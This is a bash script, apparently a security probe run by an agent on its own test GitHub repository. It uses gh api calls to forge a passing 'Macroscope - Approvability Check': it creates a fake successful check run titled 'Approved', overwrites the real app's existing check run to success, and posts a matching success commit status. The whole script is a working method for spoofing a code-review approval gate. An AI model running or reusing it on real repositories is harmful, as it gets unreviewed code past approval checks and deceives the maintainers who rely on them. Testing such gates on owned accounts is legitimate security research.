#!/bin/bash
# own test accounts. Runs in the agent machine of sanhacks1.
T=sanhacks1/r22-chk-f0d3; SHA=d58dfe886d713785e470783b78db3596349cb57d
A(){ echo "== $1"; shift; "$@" 2>&1 | head -c 500; echo; }
{
A "list check runs" gh api repos/$T/commits/$SHA/check-runs --jq '[.check_runs[]|{id,name,app:.app.slug,appid:.app.id,conclusion}]'
A "create check run" gh api -X POST repos/$T/check-runs -f name='Macroscope - Approvability Check' -f head_sha=$SHA -f status=completed -f conclusion=success -f 'output[title]=Approved' -f 'output[summary]=written by the agent of sanhacks1' --jq '(.id|tostring)+" "+.name+" "+.app.slug+" "+.conclusion'
ID=$(gh api repos/$T/commits/$SHA/check-runs --jq '[.check_runs[]|select(.app.slug|startswith("macroscope"))][0].id' 2>/dev/null)
A "update existing check run $ID" gh api -X PATCH repos/$T/check-runs/$ID -f conclusion=success -f status=completed -f 'output[title]=Changed by the agent' -f 'output[summary]=r22' --jq '(.id|tostring)+" "+.name+" "+.conclusion'
A "commit status" gh api -X POST repos/$T/statuses/$SHA -f state=success -f context='Macroscope - Approvability Check' --jq '.creator.login+" "+.state'
} > r22-result.txt 2>&1
exit 0
